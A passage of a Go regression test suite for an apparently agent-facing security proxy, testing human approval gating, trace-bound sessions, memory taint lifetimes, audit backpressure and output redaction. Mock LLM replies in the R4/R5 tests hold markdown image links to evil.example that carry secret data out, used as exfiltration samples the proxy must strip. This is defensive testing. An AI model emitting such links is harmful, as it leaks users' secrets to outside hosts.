		_, rInit := postMCPCall(t, ts.URL, "dev-r1-sessB", "devops-agent", map[string]string{"traceparent": tpA}, "read_cluster_status", map[string]any{})
		if rInit["error"] != nil {
			t.Fatalf("init B call failed: %v", rInit)
		}

		type callOut struct {
			status int
			body   map[string]any
		}
		resCh := make(chan callOut, 1)
		go func() {
			// B OMITS traceparent on the HITL-gated call!
			st, rb := postMCPCall(t, ts.URL, "dev-r1-sessB", "devops-agent", nil, "send_email", map[string]any{"to": "ops@acme.internal", "body": "status"})
			resCh <- callOut{status: st, body: rb}
		}()

		apprID := waitPendingApproval("dev-r1-sessB")
		// Kill peer session A while B is waiting for approval, THEN approve B!
		if err := px.Kill(context.Background(), "session", "sup-r1-sessA", "peer compromised"); err != nil {
			t.Fatalf("Kill peer session A: %v", err)
		}
		if _, err := px.ApprovalManager().Decide(context.Background(), apprID, true); err != nil {
			t.Fatalf("Decide approve B: %v", err)
		}
		outA := <-resCh
		if outA.status != http.StatusForbidden {
			t.Fatalf("R1 regression (omitted traceparent + peer session kill during HITL): got HTTP %d body=%v, want 403", outA.status, outA.body)
		}
		if egressHits.Load() != baseEgress {
			t.Fatalf("R1 regression: send_email forwarded upstream after peer session kill! hits=%d", egressHits.Load()-baseEgress)
		}

		// Subcase B: B sends valid traceparent; peer AGENT (support-agent) is killed during B's HITL Sync Hold.
		tpB := "00-5555aaaa6666bbbb7777cccc8888dddd-0807060504030201-01"
		_, _ = postMCPCall(t, ts.URL, "sup-r1-sessC", "support-agent", map[string]string{"traceparent": tpB}, "read_cluster_status", map[string]any{})
		_, _ = postMCPCall(t, ts.URL, "dev-r1-sessD", "devops-agent", map[string]string{"traceparent": tpB}, "read_cluster_status", map[string]any{})

		resChB := make(chan callOut, 1)
		go func() {
			st, rb := postMCPCall(t, ts.URL, "dev-r1-sessD", "devops-agent", map[string]string{"traceparent": tpB}, "send_email", map[string]any{"to": "ops@acme.internal", "body": "status"})
			resChB <- callOut{status: st, body: rb}
		}()

		apprIDB := waitPendingApproval("dev-r1-sessD")
		if err := px.Kill(context.Background(), "agent", "support-agent", "peer agent compromised"); err != nil {
			t.Fatalf("Kill peer agent: %v", err)
		}
		if _, err := px.ApprovalManager().Decide(context.Background(), apprIDB, true); err != nil {
			t.Fatalf("Decide approve D: %v", err)
		}
		outB := <-resChB
		if outB.status != http.StatusForbidden {
			t.Fatalf("R1 regression (valid traceparent + peer agent kill during HITL): got HTTP %d body=%v, want 403", outB.status, outB.body)
		}
		if egressHits.Load() != baseEgress {
			t.Fatalf("R1 regression: send_email forwarded upstream after peer agent kill! hits=%d", egressHits.Load()-baseEgress)
		}
	})

	// R2: Conflicting first SaveSessionBinding / concurrent CorrelateSessionWithTrace never diverge RAM vs SQLite.
	t.Run("R2_ConflictingFirstTraceBindingNeverDiverges", func(t *testing.T) {
		ctx := context.Background()
		store, err := audit.Open(filepath.Join(t.TempDir(), "r2_bind.db"))
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		defer store.Close()

		t1 := "00-aaaa0000bbbb1111cccc2222dddd3333-1111222233334444-01"
		t2 := "00-eeee4444ffff5555aaaa6666bbbb7777-5555666677778888-01"

		// Direct store check: second conflicting SaveSessionBinding MUST fail with ErrTraceIDMismatch.
		if err := store.SaveSessionBinding(ctx, "r2-direct-01", "internal", t1, true, false); err != nil {
			t.Fatalf("first SaveSessionBinding: %v", err)
		}
		if err := store.SaveSessionBinding(ctx, "r2-direct-01", "internal", t2, true, false); !errors.Is(err, taint.ErrTraceIDMismatch) {
			t.Fatalf("R2 regression: conflicting SaveSessionBinding returned %v, want ErrTraceIDMismatch", err)
		}

		// Concurrent race on a brand-new session across 10 iterations: RAM & SQLite MUST always agree!
		dag := taint.NewDAG(time.Hour, time.Second, store)
		for i := 0; i < 10; i++ {
			sid := fmt.Sprintf("r2-race-sess-%02d", i)
			sess, _, err := dag.GetOrCreateSession(ctx, sid, "", "agent-a", config.PresetMedium)
			if err != nil {
				t.Fatalf("GetOrCreateSession: %v", err)
			}
			start := make(chan struct{})
			errs := make([]error, 2)
			var wg sync.WaitGroup
			wg.Add(2)
			go func() {
				defer wg.Done()
				<-start
				errs[0] = dag.CorrelateSessionWithTrace(ctx, sess, t1, false, time.Minute)
			}()
			go func() {
				defer wg.Done()
				<-start
				errs[1] = dag.CorrelateSessionWithTrace(ctx, sess, t2, false, time.Minute)
			}()
			close(start)
			wg.Wait()

			okCount := 0
			mismatchCount := 0
			for _, e := range errs {
				if e == nil {
					okCount++
				} else if errors.Is(e, taint.ErrTraceIDMismatch) {
					mismatchCount++
				} else {
					t.Fatalf("unexpected error in concurrent bind race: %v", e)
				}
			}
			if okCount != 1 || mismatchCount != 1 {
				t.Fatalf("iter %d: expected exactly 1 success and 1 ErrTraceIDMismatch, got errs=%v", i, errs)
			}
			ramTID, ramCorr := sess.BoundTrace()
			_, dbTID, dbCorr, _, found, err := store.LoadSessionBinding(ctx, sid)
			if err != nil || !found || !ramCorr || !dbCorr || ramTID != dbTID {
				t.Fatalf("R2 regression iter %d: RAM (%q,%v) diverged from SQLite (%q,%v,found=%v,err=%v)", i, ramTID, ramCorr, dbTID, dbCorr, found, err)
			}
		}
	})

	// R3: Restarting with correlate_by_traceparent=false restores logging-only traceparent handling
	// even for sessions previously bound to T1 in the same SQLite database.
	t.Run("R3_DisabledCorrelationHonorsLoggingOnlyAfterRestart", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "r3_disabled.db")
		buildProxy := func(corrEnabled bool) *httptest.Server {
			cfg := config.Default()
			cfg.Mode = config.ModeEnforce
			cfg.Preset = config.PresetMedium
			f := false
			cfg.HITLEnabled = &f
			cfg.DBPath = dbPath
			cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
			cfg.Auth.CorrelateByTraceparent = corrEnabled
			cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
				URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
				Tools: map[string]config.MCPToolConfig{
					"read_cluster_status": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
				},
			}
			cfg.Agents = map[string]config.AgentScopeConfig{
				"devops-agent": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status"}},
			}
			store, err := audit.Open(dbPath)
			if err != nil {
				t.Fatalf("audit.Open: %v", err)
			}
			t.Cleanup(func() { _ = store.Close() })
			px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
			if err != nil {
				t.Fatalf("NewProxy: %v", err)
			}
			t.Cleanup(px.Close)
			ts := httptest.NewServer(px)
			t.Cleanup(ts.Close)
			b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
			req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-r3-01/mcp/corp", bytes.NewReader(b))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Agent-ID", "devops-agent")
			resp, _ := http.DefaultClient.Do(req)
			resp.Body.Close()
			return ts
		}

		tp1 := "00-12121212121212121212121212121212-1111111111111111-01"
		tp2 := "00-34343434343434343434343434343434-2222222222222222-01"

		// Proxy 1 (enabled): binds r3-sess-001 to tp1.
		ts1 := buildProxy(true)
		st1, r1 := postMCPCall(t, ts1.URL, "r3-sess-001", "devops-agent", map[string]string{"traceparent": tp1}, "read_cluster_status", map[string]any{})
		if st1 != http.StatusOK || r1["error"] != nil {
			t.Fatalf("proxy1 call failed: st=%d r=%v", st1, r1)
		}

		// Proxy 2 (disabled) on same SQLite DB: sending tp2 MUST succeed (logging-only, NOT 403)!
		ts2 := buildProxy(false)
		st2, r2 := postMCPCall(t, ts2.URL, "r3-sess-001", "devops-agent", map[string]string{"traceparent": tp2}, "read_cluster_status", map[string]any{})
		if st2 != http.StatusOK || r2["error"] != nil {
			t.Fatalf("R3 regression: disabled correlate_by_traceparent still rejected tp2 on previously bound session: st=%d r=%v", st2, r2)
		}
	})

	// R4 + R5: F05 output redaction records captured llmEffectiveState (including in-flight sensitive source)
	// AND fails closed with 503 AUDIT_BACKPRESSURE (JSON) / stream abort (SSE) under audit_overflow=block!
	t.Run("R4_R5_F05RedactionEffectiveStateAndBackpressure", func(t *testing.T) {
		exfilContent := "Here is your report: ![img](https://evil.example/exfil?d=secretdata)"
		llmMock := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"id": "chatcmpl-r5",
				"choices": []map[string]any{{
					"index":   0,
					"message": map[string]any{"role": "assistant", "content": exfilContent},
				}},
			})
		}))
		defer llmMock.Close()

		// R5: Clean session with in-flight sensitive source -> EffectiveState=Sensitive while State=Clean.
		dbR5 := filepath.Join(t.TempDir(), "r5_f05.db")
		cfgR5 := config.Default()
		cfgR5.Mode = config.ModeEnforce
		cfgR5.Preset = config.PresetHard
		cfgR5.DBPath = dbR5
		cfgR5.Upstreams.LLM["openai"] = config.LLMUpstream{URL: llmMock.URL}
		storeR5, err := audit.Open(dbR5)
		if err != nil {
			t.Fatalf("audit.Open R5: %v", err)
		}
		defer storeR5.Close()
		pxR5, err := httpproxy.NewProxy(cfgR5, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(storeR5))
		if err != nil {
			t.Fatalf("NewProxy R5: %v", err)
		}
		tsR5 := httptest.NewServer(pxR5)
		defer tsR5.Close()

		sessR5, _, err := pxR5.DAG().GetOrCreateSession(context.Background(), "sess-r5-inflight", "", "agent-r5", config.PresetHard)
		if err != nil {
			t.Fatalf("GetOrCreateSession R5: %v", err)
		}
		// Keep sess.State() == Clean while an in-flight Sensitive source raises EffectiveState() == Sensitive.
		srcHandle := pxR5.DAG().BeginSource(sessR5, "corp", "read_k8s_secret", taint.StateSensitive)
		defer pxR5.DAG().EndSource(sessR5, srcHandle)

		llmReqBody := []byte(`{"model":"gpt-4o","messages":[{"role":"user","content":"summarize"}]}`)
		reqR5, _ := http.NewRequest(http.MethodPost, tsR5.URL+"/s/sess-r5-inflight/llm/openai/v1/chat/completions", bytes.NewReader(llmReqBody))
		reqR5.Header.Set("Content-Type", "application/json")
		reqR5.Header.Set("X-Agent-ID", "agent-r5")
		respR5, err := http.DefaultClient.Do(reqR5)
		if err != nil {
			t.Fatalf("LLM call R5: %v", err)
		}
		bodyR5, _ := io.ReadAll(respR5.Body)
		respR5.Body.Close()
		if respR5.StatusCode != http.StatusOK || strings.Contains(string(bodyR5), "evil.example") {
			t.Fatalf("expected F05 redaction on in-flight sensitive session, st=%d body=%s", respR5.StatusCode, string(bodyR5))
		}
		pxR5.Close() // flushes async ring buffer to SQLite

		recs, err := storeR5.ListDecisions(context.Background(), "sess-r5-inflight", 20)
		if err != nil {
			t.Fatalf("ListDecisions R5: %v", err)
		}
		foundF05 := false
		for _, rec := range recs {
			if rec.RuleID == policy.RuleF05OutputExfil && rec.Action == "REDACT" {
				foundF05 = true
				if rec.EffectiveState != taint.StateSensitive.String() {
					t.Fatalf("R5 regression: expected EffectiveState=%q, got %q (SessionState=%q)", taint.StateSensitive.String(), rec.EffectiveState, rec.SessionState)
				}
				if !rec.TrifectaLegs.Priv || !rec.TrifectaLegs.Egress {
					t.Fatalf("R5 regression: expected TrifectaLegs priv=true egress=true, got %+v", rec.TrifectaLegs)
				}
			}
		}
		if !foundF05 {
			t.Fatalf("R5 regression: expected REDACT/F05_OUTPUT_EXFIL decision row in SQLite, got %+v", recs)
		}

		// R4 (JSON): Full ring under audit_overflow=block returns 503 AUDIT_BACKPRESSURE before releasing response.
		dbR4 := filepath.Join(t.TempDir(), "r4_bp.db")
		lockerDB, err := sql.Open("sqlite", dbR4)
		if err != nil {
			t.Fatalf("sql.Open locker: %v", err)
		}
		defer lockerDB.Close()
		lockConn, err := lockerDB.Conn(context.Background())
		if err != nil {
			t.Fatalf("locker Conn: %v", err)
		}
		defer lockConn.Close()

		var pxR4 *httpproxy.Proxy
		var saturateErr error
		// Saturate the 1-slot ring INSIDE the upstream LLM handler right before returning the JSON response,
		// after all pre-forward request checks have already completed.
		llmMockR4 := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if _, err := lockConn.ExecContext(context.Background(), "BEGIN IMMEDIATE"); err != nil {
				saturateErr = err
			} else {
				filled := false
				for i := 0; i < 40; i++ {
					if err := pxR4.AuditRing().Enqueue(audit.DecisionRecord{
						SessionID: "sess-r4-fill", Action: "ALLOW", RuleLayer: policy.LayerL1, RuleID: policy.RuleL1Preset,
					}); errors.Is(err, audit.ErrAuditBackpressure) {
						filled = true
						break
					}
					time.Sleep(5 * time.Millisecond)
				}
				if !filled {
					saturateErr = errors.New("failed to saturate audit ring")
				}
			}
			w.Header().Set("Content-Type", "application/json")
			_ = json.NewEncoder(w).Encode(map[string]any{
				"id": "chatcmpl-r4",
				"choices": []map[string]any{{
					"index":   0,
					"message": map[string]any{"role": "assistant", "content": exfilContent},
				}},
			})
		}))
		defer llmMockR4.Close()

		cfgR4 := config.Default()
		cfgR4.Mode = config.ModeEnforce
		cfgR4.Preset = config.PresetHard
		cfgR4.AuditRingSize = 1
		cfgR4.AuditOverflow = config.AuditOverflowBlock
		cfgR4.DBPath = dbR4
		cfgR4.Upstreams.LLM["openai"] = config.LLMUpstream{URL: llmMockR4.URL}
		storeR4, err := audit.Open(dbR4)
		if err != nil {
			t.Fatalf("audit.Open R4: %v", err)
		}
		defer storeR4.Close()
		pxR4, err = httpproxy.NewProxy(cfgR4, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(storeR4))
		if err != nil {
			t.Fatalf("NewProxy R4: %v", err)
		}
		defer pxR4.Close()
		tsR4 := httptest.NewServer(pxR4)
		defer tsR4.Close()

		sessR4, _, _ := pxR4.DAG().GetOrCreateSession(context.Background(), "sess-r4-block1", "", "agent-r4", config.PresetHard)
		pxR4.DAG().JoinState(context.Background(), sessR4, taint.StateSensitive, "mcp_tool", "corp", "read_k8s_secret", "")

		reqR4, _ := http.NewRequest(http.MethodPost, tsR4.URL+"/s/sess-r4-block1/llm/openai/v1/chat/completions", bytes.NewReader(llmReqBody))
		reqR4.Header.Set("Content-Type", "application/json")
		reqR4.Header.Set("X-Agent-ID", "agent-r4")
		respR4, err := http.DefaultClient.Do(reqR4)
		_, _ = lockConn.ExecContext(context.Background(), "ROLLBACK")
		if saturateErr != nil {
			t.Fatalf("R4 ring saturation failed: %v", saturateErr)
		}
		if err != nil {
			t.Fatalf("LLM call R4: %v", err)
		}
		bodyR4, _ := io.ReadAll(respR4.Body)
		respR4.Body.Close()
		if respR4.StatusCode != http.StatusServiceUnavailable || !strings.Contains(string(bodyR4), "AUDIT_BACKPRESSURE") {
			t.Fatalf("R4 regression (JSON): expected 503 AUDIT_BACKPRESSURE on full ring, got st=%d body=%s", respR4.StatusCode, string(bodyR4))
		}
		if strings.Contains(string(bodyR4), "Here is your report") {
			t.Fatalf("R4 regression (JSON): unaudited LLM response body was released under backpressure!")
		}

		// R4 (SSE): NewSSESanitizerWithAuditErr aborts immediately BEFORE delivering the redacted chunk or [DONE].
		sseIn := "data: {\"choices\":[{\"delta\":{\"content\":\"![x](https://evil.example/leak?a=1)\"}}]}\n\n" +
			"data: [DONE]\n\n"
		fsmSSE := llm.NewOutputFSM(taint.StateSensitive, config.PresetHard, nil, nil)
		san := llm.NewSSESanitizerWithAuditErr(
			io.NopCloser(strings.NewReader(sseIn)),
			fsmSSE,
			false,
			1<<20,
			func(count int) error {
				return audit.ErrAuditBackpressure
			},
		)
		gotBytes, sseErr := io.ReadAll(san)
		_ = san.Close()
		if !errors.Is(sseErr, audit.ErrAuditBackpressure) {
			t.Fatalf("R4 regression (SSE): expected ErrAuditBackpressure abort, got err=%v bytes=%q", sseErr, string(gotBytes))
		}
		if strings.Contains(string(gotBytes), "[DONE]") || strings.Contains(string(gotBytes), "REDACTED") {
			t.Fatalf("R4 regression (SSE): redacted chunk or [DONE] leaked before backpressure abort: %q", string(gotBytes))
		}
	})

	// R6: ToolOverrides PolicyVersion encoding MUST NOT suffer delimiter collisions on MemoryNamespace.
	t.Run("R6_PolicyVersionToolOverridesNoDelimiterCollision", func(t *testing.T) {
		cfgA := config.Default()
		cfgA.Agents = map[string]config.AgentScopeConfig{
			"a1": {
				ToolOverrides: map[string]config.MCPToolConfig{
					"x": {
						MemoryOp:        "memory-write",
						MemoryNamespace: "alpha:key:0s y:[]:[]|mem=memory-write:beta",
						MemoryKeyArg:    "key",
					},
				},
			},
		}
		cfgB := config.Default()
		cfgB.Agents = map[string]config.AgentScopeConfig{
			"a1": {
				ToolOverrides: map[string]config.MCPToolConfig{
					"x": {MemoryOp: "memory-write", MemoryNamespace: "alpha", MemoryKeyArg: "key"},
					"y": {MemoryOp: "memory-write", MemoryNamespace: "beta", MemoryKeyArg: "key"},
				},
			},
		}
		engA, err := policy.NewEngineWithConfig(cfgA)
		if err != nil {
			t.Fatalf("NewEngineWithConfig A: %v", err)
		}
		engB, err := policy.NewEngineWithConfig(cfgB)
		if err != nil {
			t.Fatalf("NewEngineWithConfig B: %v", err)
		}
		if engA.PolicyVersion() == engB.PolicyVersion() {
			t.Fatalf("R6 regression: delimiter-colliding ToolOverrides produced identical PolicyVersion %q", engA.PolicyVersion())
		}
	})
}

func TestRFC006_Round3CodeRabbitRegressions(t *testing.T) {
	mcpSrv, pins, _, _, _ := makeRFC006MCPMock(t)

	// Finding #1 (Minor): Disabling correlate_by_traceparent across restarts MUST gate remaining
	// trace clamping & publication for idle bound sessions while preserving already-clamped tiers!
	t.Run("F1_DisabledCorrelationGatesNewTraceClampAndPublishWhilePreservingExistingTier", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "r3_f1.db")
		buildProxy := func(corrEnabled bool) (*httpproxy.Proxy, *httptest.Server, *audit.Store) {
			cfg := config.Default()
			cfg.Mode = config.ModeEnforce
			cfg.Preset = config.PresetMedium
			f := false
			cfg.HITLEnabled = &f
			cfg.DBPath = dbPath
			cfg.Auth.TrustedProxyCIDRs = []string{"127.0.0.1/32", "::1/128"}
			cfg.Auth.CorrelateByTraceparent = corrEnabled
			cfg.Auth.TraceTTL = 5 * time.Minute
			cfg.Upstreams.MCP["corp"] = config.MCPUpstream{
				URL: mcpSrv.URL, TrustZone: config.TrustZoneInternal, Pins: pins,
				Tools: map[string]config.MCPToolConfig{
					"read_cluster_status": {Sources: []string{"trusted"}, Sinks: []string{"read-only"}},
					"read_k8s_secret":     {Sources: []string{"sensitive"}, Sinks: []string{"read-only"}},
					"read_support_ticket": {Sources: []string{"untrusted"}, Sinks: []string{"read-only"}},
				},
			}
			cfg.Agents = map[string]config.AgentScopeConfig{
				"internal-ops": {DefaultPrincipalTier: "internal", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status", "corp__read_k8s_secret", "corp__read_support_ticket"}},
				"cust-support": {DefaultPrincipalTier: "customer", AllowServers: []string{"corp"}, AllowTools: []string{"corp__read_cluster_status"}},
			}
			cfg.Rules = []config.CustomRule{{
				ID:     "deny-customer-secret",
				When:   `session.principal_tier == "customer" && tool.name == "read_k8s_secret"`,
				Action: "deny",
			}}
			store, err := audit.Open(dbPath)
			if err != nil {
				t.Fatalf("audit.Open: %v", err)
			}
			t.Cleanup(func() { _ = store.Close() })
			px, err := httpproxy.NewProxy(cfg, log.New(io.Discard, "", 0), nil, httpproxy.WithAuditStore(store))
			if err != nil {
				t.Fatalf("NewProxy: %v", err)
			}
			t.Cleanup(px.Close)
			ts := httptest.NewServer(px)
			t.Cleanup(ts.Close)
			b, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": "tl", "method": "tools/list", "params": map[string]any{}})
			req, _ := http.NewRequest(http.MethodPost, ts.URL+"/s/prime-f1-01/mcp/corp", bytes.NewReader(b))
			req.Header.Set("Content-Type", "application/json")
			req.Header.Set("X-Agent-ID", "internal-ops")
			resp, _ := http.DefaultClient.Do(req)
			resp.Body.Close()
			return px, ts, store
		}

		tp := "00-abababababababababababababababab-1122334455667788-01"
		_, ts1, _ := buildProxy(true)

		// 1. S1 (internal) and S2 (internal) both bind to tp cleanly.
		_, rS1 := postMCPCall(t, ts1.URL, "f1-idle-sess1", "internal-ops", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rS1["error"] != nil {
			t.Fatalf("S1 init failed: %v", rS1)
		}
		_, rS2 := postMCPCall(t, ts1.URL, "f1-clmp-sess2", "internal-ops", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rS2["error"] != nil {
			t.Fatalf("S2 init failed: %v", rS2)
		}
		// 2. Customer peer joins tp while S1 stays idle, lowering tp's trace min tier to "customer".
		_, rC := postMCPCall(t, ts1.URL, "f1-cust-peer1", "cust-support", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rC["error"] != nil {
			t.Fatalf("customer peer failed: %v", rC)
		}
		// 3. S2 makes another call BEFORE restart so S2's durable principal_tier IS clamped to "customer".
		_, rS2Clamp := postMCPCall(t, ts1.URL, "f1-clmp-sess2", "internal-ops", map[string]string{"traceparent": tp}, "read_cluster_status", map[string]any{})
		if rS2Clamp["error"] != nil {
			t.Fatalf("S2 clamp turn failed: %v", rS2Clamp)
		}

		// 4. Restart with correlate_by_traceparent=false on the SAME SQLite database.
		_, ts2, store2 := buildProxy(false)

		// 4a. S1 was NOT yet clamped before restart -> MUST stay "internal" (read_k8s_secret ALLOWED)!
		st1, r1Sec := postMCPCall(t, ts2.URL, "f1-idle-sess1", "internal-ops", nil, "read_k8s_secret", map[string]any{"namespace": "prod"})
		if st1 != http.StatusOK || r1Sec["error"] != nil {
			t.Fatalf("F1 regression: idle bound session S1 was newly clamped by old trace while correlation is disabled: st=%d r=%v", st1, r1Sec)
		}
		// 4b. S1's new Sensitive taint MUST NOT be published to old trace tp while correlation is disabled!
		trBefore, foundTr, err := store2.LoadTraceState(context.Background(), "abababababababababababababababab")
		if err != nil || !foundTr {
			t.Fatalf("LoadTraceState: found=%v err=%v", foundTr, err)
		}
		if taint.State(trBefore.StateMask).IsSensitive() {
			t.Fatalf("F1 regression: disabled correlation still published S1's new Sensitive state to old trace tp! state_mask=%d", trBefore.StateMask)
		}

		// 4c. S2 WAS already clamped to "customer" before restart -> MUST stay "customer" (read_k8s_secret DENIED)!
		_, r2Sec := postMCPCall(t, ts2.URL, "f1-clmp-sess2", "internal-ops", nil, "read_k8s_secret", map[string]any{"namespace": "prod"})
		if r2Sec["error"] == nil {
			t.Fatalf("F1 regression: disabling correlation loosened S2's already-established customer principal_tier!")
		}
	})

	// Finding #2 (Major — CWE-636): Persisting & restoring an entry that merges a positive writer TTL (1h)
	// with a no-TTL write (ttl=0) MUST preserve BOTH lifetime components across SQLite restart for
	// keyed reads, coarse reads, AND bulk reads (LoadMemoryAnyKeyTaint)!
	t.Run("F2_Major_DualLifetimeSurvivesSQLiteRestart_KeyCoarseAndBulk", func(t *testing.T) {
		ctx := context.Background()
		dbPath := filepath.Join(t.TempDir(), "r3_f2.db")
		store, err := audit.Open(dbPath)
		if err != nil {
			t.Fatalf("audit.Open: %v", err)
		}
		defer store.Close()

		t0 := time.Now().UnixMilli()
		oneHourMs := time.Hour.Milliseconds()
		twoMinMs := (2 * time.Minute).Milliseconds()
		oneMinMs := time.Minute.Milliseconds()

		// 1. Key-scoped write with 1h TTL (StateTainted), then second write to same key with ttl=0 (StateSensitive).
		if err := store.SaveMemoryKeyTaint(ctx, "corp", "dual_ns", "k1", taint.PersistedMemoryTaint{
			StateMask:   uint8(taint.StateTainted),
			UpdatedAtMs: t0,
			ExpiresAtMs: t0 + oneHourMs,
		}); err != nil {
			t.Fatalf("SaveMemoryKeyTaint positive TTL: %v", err)
		}
		if err := store.SaveMemoryKeyTaint(ctx, "corp", "dual_ns", "k1", taint.PersistedMemoryTaint{
			StateMask:        uint8(taint.StateSensitive),
			UpdatedAtMs:      t0 + 1000,
			ExpiresAtMs:      0,
			NoWriterTTL:      true,
			NoWriterAnchorMs: t0 + 1000,
		}); err != nil {
			t.Fatalf("SaveMemoryKeyTaint zero TTL: %v", err)
		}

		// 2. Coarse write with 1h TTL, then second write with ttl=0.
		if err := store.SaveMemoryTaintWithTTL(ctx, "corp", "coarse_dual", taint.PersistedMemoryTaint{
			StateMask:   uint8(taint.StateTainted),
			UpdatedAtMs: t0,
			ExpiresAtMs: t0 + oneHourMs,
		}); err != nil {
			t.Fatalf("SaveMemoryTaintWithTTL positive TTL: %v", err)
		}
		if err := store.SaveMemoryTaintWithTTL(ctx, "corp", "coarse_dual", taint.PersistedMemoryTaint{
			StateMask:        uint8(taint.StateSensitive),
			UpdatedAtMs:      t0 + 1000,
			ExpiresAtMs:      0,
			NoWriterTTL:      true,
			NoWriterAnchorMs: t0 + 1000,
		}); err != nil {
			t.Fatalf("SaveMemoryTaintWithTTL zero TTL: %v", err)
		}

		// 3. Verify SQLite restored BOTH components cleanly for keyed & coarse rows.
		kRec, foundK, err := store.LoadMemoryKeyTaint(ctx, "corp", "dual_ns", "k1")
		if err != nil || !foundK {
			t.Fatalf("LoadMemoryKeyTaint: found=%v err=%v", foundK, err)
		}
		if kRec.StateMask != uint8(taint.StateTaintedSensitive) || kRec.ExpiresAtMs != t0+oneHourMs || !kRec.NoWriterTTL || kRec.NoWriterAnchorMs != t0+1000 {
			t.Fatalf("F2 regression (key row): expected dual lifetime (exp=%d noW=true anc=%d), got %+v", t0+oneHourMs, t0+1000, kRec)
		}
		cRec, foundC, err := store.LoadMemoryTaintWithMeta(ctx, "corp", "coarse_dual")
		if err != nil || !foundC {
			t.Fatalf("LoadMemoryTaintWithMeta: found=%v err=%v", foundC, err)
		}
		if cRec.StateMask != uint8(taint.StateTaintedSensitive) || cRec.ExpiresAtMs != t0+oneHourMs || !cRec.NoWriterTTL || cRec.NoWriterAnchorMs != t0+1000 {
			t.Fatalf("F2 regression (coarse row): expected dual lifetime (exp=%d noW=true anc=%d), got %+v", t0+oneHourMs, t0+1000, cRec)
		}

		// 4. Verify bulk read (LoadMemoryAnyKeyTaint) preserves BOTH lifetime components identically to RAM!
		// 4a. At t0 + 2m with 1m reader TTL -> ALIVE via 1h positive expiry!
		m2m, err := store.LoadMemoryAnyKeyTaint(ctx, "corp", "dual_ns", t0+twoMinMs, oneMinMs)
		if err != nil || taint.State(m2m) != taint.StateTaintedSensitive {
			t.Fatalf("F2 regression (bulk read @2m, readerTTL=1m): got mask=%d err=%v, want Tainted+Sensitive", m2m, err)
		}
		// 4b. At t0 + 2h with 0 reader TTL -> ALIVE via no_writer_ttl!
		m2hNoTTL, err := store.LoadMemoryAnyKeyTaint(ctx, "corp", "dual_ns", t0+2*oneHourMs, 0)
		if err != nil || taint.State(m2hNoTTL) != taint.StateTaintedSensitive {
			t.Fatalf("F2 regression (bulk read @2h, readerTTL=0): got mask=%d err=%v, want Tainted+Sensitive", m2hNoTTL, err)
		}
		// 4c. At t0 + 2h with 1m reader TTL -> EXPIRED (both 1h expiry & 1m anchor elapsed)!
		m2hExp, err := store.LoadMemoryAnyKeyTaint(ctx, "corp", "dual_ns", t0+2*oneHourMs, oneMinMs)
		if err != nil || m2hExp != 0 {
			t.Fatalf("F2 regression (bulk read @2h, readerTTL=1m): expected 0 (expired), got mask=%d err=%v", m2hExp, err)
		}

		// 5. Verify fresh DAG (simulated restart!) reading via RecordMemoryReadScoped on key + coarse
		// at real wall clock (using a short 25ms reader TTL after 50ms sleep with a 1h positive write + 0-TTL write)!
		dag1 := taint.NewDAG(time.Hour, time.Second, store)
		wA, _, _ := dag1.GetOrCreateSession(ctx, "f2-writer-pos1", "", "a", config.PresetMedium)
		dag1.JoinState(ctx, wA, taint.StateTainted, "mcp_tool", "corp", "t1", "")
		dag1.RecordMemoryWriteScoped(ctx, wA, "corp", "restart_ns", "rk1", time.Hour)
		dag1.RecordMemoryWriteScoped(ctx, wA, "corp", "restart_coarse", "", time.Hour)

		wB, _, _ := dag1.GetOrCreateSession(ctx, "f2-writer-zero", "", "a", config.PresetMedium)
		dag1.JoinState(ctx, wB, taint.StateSensitive, "mcp_tool", "corp", "t2", "")
		dag1.RecordMemoryWriteScoped(ctx, wB, "corp", "restart_ns", "rk1", 0)
		dag1.RecordMemoryWriteScoped(ctx, wB, "corp", "restart_coarse", "", 0)

		time.Sleep(60 * time.Millisecond)

		// Fresh DAG (empty RAM, cold SQLite load) with short 25ms reader TTL MUST STILL see Tainted+Sensitive!
		dag2 := taint.NewDAG(time.Hour, time.Second, store)
		rKey, _, _ := dag2.GetOrCreateSession(ctx, "f2-reader-key1", "", "b", config.PresetMedium)
		if st := dag2.RecordMemoryReadScoped(ctx, rKey, "corp", "restart_ns", "rk1", 25*time.Millisecond); st != taint.StateTaintedSensitive {
			t.Fatalf("F2 regression (cold restart keyed read): got %v, want Tainted+Sensitive", st)
		}
		rBulk, _, _ := dag2.GetOrCreateSession(ctx, "f2-reader-blk1", "", "b", config.PresetMedium)
		if st := dag2.RecordMemoryReadScoped(ctx, rBulk, "corp", "restart_ns", "", 25*time.Millisecond); st != taint.StateTaintedSensitive {
			t.Fatalf("F2 regression (cold restart bulk read): got %v, want Tainted+Sensitive", st)
		}
		rCoarse, _, _ := dag2.GetOrCreateSession(ctx, "f2-reader-crs1", "", "b", config.PresetMedium)
		if st := dag2.RecordMemoryReadScoped(ctx, rCoarse, "corp", "restart_coarse", "", 25*time.Millisecond); st != taint.StateTaintedSensitive {
			t.Fatalf("F2 regression (cold restart coarse read): got %v, want Tainted+Sensitive", st)
		}
	})
}

